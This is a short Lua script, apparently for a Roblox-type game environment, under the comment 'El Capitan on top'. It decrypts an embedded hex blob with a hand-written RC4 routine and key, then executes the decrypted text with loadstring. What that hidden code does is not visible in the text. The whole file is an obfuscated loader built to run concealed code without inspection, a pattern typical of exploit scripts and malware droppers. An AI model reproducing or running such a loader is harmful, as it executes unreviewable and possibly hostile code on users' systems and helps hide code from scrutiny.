--[[ ⚓ El Capitan on top ]]
local k="3bfae65925736c09981f30d974605404d09186f0f34263684ca198801119dc73"
local d="c012f735c1f6090f43a0274640e25d679d0ccb8cb6a610c8d74c476e28de14216ddde5876647a43579c310ef2e34fe8a882c9fd0af803fd30552d07f5c634bf294c81c01306657e3a46545527e3633c11490ead688d1a3e133952aab3cf8d3177b8a9e773d4e9345fcf7223cfe1e9a69db65ababafec30092b58bf40fe82ccd38f5e9224e4f970e5d33d668949f893a1c67d228de72d69e9ce21fb62e045cea353484138248303eafd51f7665021d516e49086b87fd6c5f6bca28b4b8bf82ca7fdc4e12fd33a59dd08df33592783a17d501ed152fa8bd398bd91f003c53b7e1905ef55a8077101e5cf40101636b0ea1e627a510d644cccabde9db70c9ac714cf46aa3ff2e2ff2eaab50fde122ea57dd4258aeb0d66557157b5a677e2987ab820c799b2e66453ffd752d86a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
